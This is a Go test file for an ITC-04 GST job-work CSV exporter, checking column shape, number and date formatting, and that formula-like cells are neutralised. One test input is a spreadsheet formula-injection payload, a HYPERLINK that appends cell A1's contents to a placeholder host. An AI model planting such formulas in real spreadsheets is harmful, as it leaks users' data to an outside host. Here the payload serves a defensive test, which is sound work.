package ports

import (
	"encoding/csv"
	"errors"
	"strings"
	"testing"

	"github.com/stretchr/testify/require"
)

// PUR-I9 / PUR-I10: each ITC-04 table is its own file in the offline tool's columns, values in rupees
// with two decimals, dates as dd-mm-yyyy, and no cell can run as a formula.
func TestWriteItc04CSV_OfficialShapeAndSafeCells(t *testing.T) {
	t.Parallel()
	d := Itc04Dto{From: "2026-10-01", To: "2026-12-31",
		Sent: []Itc04SentDto{{ChallanNo: "JW-0001", ChallanDate: "2026-11-30", StateCode: "27", JobWorker: "x",
			Description: `=HYPERLINK("http://x/?"&A1,"open")`, UQC: "NOS", Qty: 400, ValuePaise: 8000050, GoodsType: "inputs",
			CGSTBps: 600, SGSTBps: 600}},
		Received: []Itc04ReceivedDto{{GSTIN: "29AAACP1234C1Z5", StateCode: "29", ChallanNo: "JW-0001", ChallanDate: "2026-11-30",
			ReceiptRef: "@JWC-9", JobWorkerChallanDate: "2026-12-02", NatureOfJobWork: "packing", Description: "Carton", UQC: "NOS",
			QtyReturned: 30, QtyConsumed: 350, QtyLost: 5}},
	}

	var out strings.Builder
	n, err := writeItc04CSV(&out, d, itc04Table4)
	require.NoError(t, err)
	require.Equal(t, 1, n)
	rows, err := csv.NewReader(strings.NewReader(out.String())).ReadAll()
	require.NoError(t, err)
	require.Equal(t, itc04Table4Header, rows[0])
	require.Equal(t, []string{"", "27", "JW-0001", "30-11-2026", "Inputs", `'=HYPERLINK("http://x/?"&A1,"open")`, "NOS", "400",
		"80000.50", "0", "6", "6", "0"}, rows[1], "an unregistered job worker carries its state; the formula is neutralised")

	out.Reset()
	n, err = writeItc04CSV(&out, d, itc04Table5A)
	require.NoError(t, err)
	require.Equal(t, 1, n)
	rows, err = csv.NewReader(strings.NewReader(out.String())).ReadAll()
	require.NoError(t, err)
	require.Equal(t, itc04Table5AHeader, rows[0])
	require.Equal(t, []string{"29AAACP1234C1Z5", "", "JW-0001", "30-11-2026", "'@JWC-9", "02-12-2026", "packing", "Carton", "NOS",
		"380", "NOS", "5"}, rows[1])
}

type brokenPipe struct{}

func (brokenPipe) Write([]byte) (int, error) { return 0, errors.New("broken pipe") }

// The audit counts the rows handed to the file, also when the last flush fails.
func TestWriteItc04CSV_AFailedFlushStillCountsTheRows(t *testing.T) {
	t.Parallel()
	n, err := writeItc04CSV(brokenPipe{}, Itc04Dto{Sent: []Itc04SentDto{{ChallanNo: "JW-0001"}}}, itc04Table4)
	require.Error(t, err)
	require.Equal(t, 1, n)
}
